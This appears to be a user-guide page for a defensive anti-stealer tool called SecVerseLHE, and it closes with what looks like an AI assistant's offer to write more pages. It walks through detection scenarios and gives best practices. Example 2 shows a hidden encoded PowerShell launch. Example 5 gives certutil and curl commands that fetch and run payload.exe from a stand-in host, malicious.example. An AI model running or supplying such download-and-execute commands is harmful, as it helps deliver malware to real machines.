# SecVerseLHE – Examples, Scenarios & Best Practices

This page walks through realistic scenarios to show how SecVerseLHE behaves and how you, as a user, should react.

---

## Example 1 – Malicious Stealer in Downloads

**Scenario**

You download a file called `invoice_viewer.exe` from an unknown source and run it. The binary:

- is located in your `Downloads` folder,
- is unsigned,
- contains a packed or encrypted payload.

**What happens**

1. **ProcessMonitor** detects the new process and resolves its path (`C:\Users\You\Downloads\invoice_viewer.exe`).
2. **Heuristics** sees that:
   - the file is in a **risky path**,
   - it is **unsigned** and not on any whitelist.
3. If risk assessment is enabled, the executable is sent to **SuspiciousFileScanner**:
   - entropy is high (> 7.2),
   - string analysis finds patterns typical for droppers or stealers.
4. SuspiciousFileScanner marks the file as `IsSuspicious = true` and sets a high score.
5. Heuristics classifies it as a **threat**.
6. **Enforcer** is called:
   - kills the process,
   - renames the file to `invoice_viewer.exe.SecVersBlocked`,
   - compresses the quarantined file.
7. You receive a tray alert:
   - “Process Killed: invoice_viewer”
   - and the file disappears from its original name in `Downloads`.

**What you should do**

- Do **not** try to run the blocked file again.
- Optionally submit it to a proper AV vendor or sandbox if you want deeper analysis.
- If you are very sure it was a false positive, only restore it if you fully trust the source.

---

## Example 2 – PowerShell Stealer with Encoded Command

**Scenario**

A cracked game you downloaded drops a script which secretly starts:

```powershell
powershell.exe -windowstyle hidden -enc <very-long-base64>
```

**What happens**

1. **IntercepterGuard** sees a new process: `powershell.exe`.
2. It reads the command line:
   - finds `-enc` / `-encodedcommand`,
   - sees `-windowstyle hidden`,
   - and notices it is not coming from a regular system path.
3. `IsObfuscated()` returns `true`.
4. IntercepterGuard kills this PowerShell process and sends a tray notification about blocked suspicious PowerShell activity.
5. In parallel, **ProcessGenealogy** can notice that this PowerShell was spawned by the cracked game launcher:
   - Recognizes this pattern as dangerous.
   - Can kill the parent process as well.
   - Notifies you that “XYZ.exe tried to start powershell.exe and was blocked.”

**What you should do**

- Assume the cracked game is **malicious**.
- Delete the entire game folder.
- Consider scanning your system with a full AV/EDR solution and changing passwords if you suspect a stealer was active before.

---

## Example 3 – Suspicious File That You Can Manually Inspect

**Scenario**

You receive an internal tool `report_tool.exe` from a colleague via USB. It is:

- unsigned,
- built with a packer to reduce size,
- located in `C:\Users\You\Desktop`.

**What happens**

1. You start `report_tool.exe`.
2. **ProcessMonitor** detects the process.
3. **SuspiciousFileScanner** calculates high entropy and finds patterns often seen in packed tools.
4. Rather than automatically killing it, SecVerseLHE:
   - shows a **“Suspicious file detected”** notification,
   - opens a popup that says:
     - high entropy (packed/obfuscated),
     - located in a user folder,
     - not signed.
5. The popup asks:
   - **Yes** → open file location in Explorer,
   - **No** → delete file,
   - **Cancel** → ignore for now.

**What you should do**

- If you know the tool and trust the developer:
  - open location, run additional checks (e.g. hash, send to VirusTotal from a safe environment),
  - only then decide whether to keep or delete.
- If in doubt, **do not** choose “Ignore” just to get rid of the warning.
- Prefer “Delete” if you cannot verify the source.

---

## Example 4 – Benign Interpreter Usage

**Scenario**

You are a developer using:

- `python.exe myscript.py`,
- `node.exe devserver.js`,
- and some PowerShell build scripts.

Your scripts:

- have no obfuscation,
- do not use `-enc` or `-encodedcommand`,
- are launched from normal dev folders.

**What happens**

- **IntercepterGuard** still sees these processes but:
  - command lines do not contain high‑risk flags or obfuscation,
  - they likely run from trusted or at least non‑high‑risk paths.
- **Heuristics** may initially treat them as unknown but:
  - if properly signed or from a trusted vendor, they are logged as trusted,
  - even when unsigned, their normal use without suspicious arguments will not be flagged.
- You can continue to work normally, with minimal or no alerts.

**Best practices**

- Keep your dev tools updated and from official sources.
- If you build your own internal tools, consider code signing them to avoid unnecessary warnings.
- Avoid “fancy obfuscation” in normal admin/dev scripts unless there is a real need.

---

## Example 5 – Stealer via LOLBins (curl / certutil)

**Scenario**

A malicious script executed earlier on your system tries to download and run a second‑stage payload using:

```cmd
certutil -urlcache -split -f http://malicious.example/payload.exe payload.exe
payload.exe
```

or

```cmd
curl http://malicious.example/payload.exe -o payload.exe
start payload.exe
```

**What happens**

1. **IntercepterGuard** detects new instances of:
   - `certutil.exe`,
   - `curl.exe`.
2. It inspects their command lines:
   - sees usage patterns typical for downloading executables.
3. Depending on your configuration and heuristics rules:
   - these processes may be blocked,
   - or at least heavily scrutinized by **SuspiciousFileScanner** once `payload.exe` starts.
4. If the downloaded `payload.exe` is a stealer:
   - it appears in a risky folder,
   - is unsigned,
   - high entropy and suspicious strings → flagged and neutralized.

**What you should do**

- Treat such blocks as **serious warnings**.
- Investigate which script or application spawned these LOLBins.
- Consider rolling back to a previous system state or restoring from a clean backup.

---

## General Best Practices When Using SecVerseLHE

- **Keep it as an extra layer, not your only defense.**
- **Do not whitelist blindly.**  
  Only add exceptions for binaries or paths you really control and trust.
- **Read the reasons in suspicious file popups.**  
  High entropy + risky path + unknown signer is usually a bad sign.
- **If you see repeated alerts from the same file**, assume compromise and:
  - remove the source of the file,
  - scan with a full AV/EDR,
  - change passwords if any sensitive data might have been exposed.
- **Regularly back up your data** so that you can afford to be conservative and delete questionable files without fear.

SecVerseLHE aims to make typical stealer and dropper behavior more visible and harder to execute silently – especially in environments where the built‑in or external antivirus is weak, disabled, or misconfigured.
```

---

If you want, I can add an extra wiki page specifically about **configuration / tuning / for developers** (how to extend the trusted publisher list, adjust risky paths, or tweak heuristics) based on your code structure.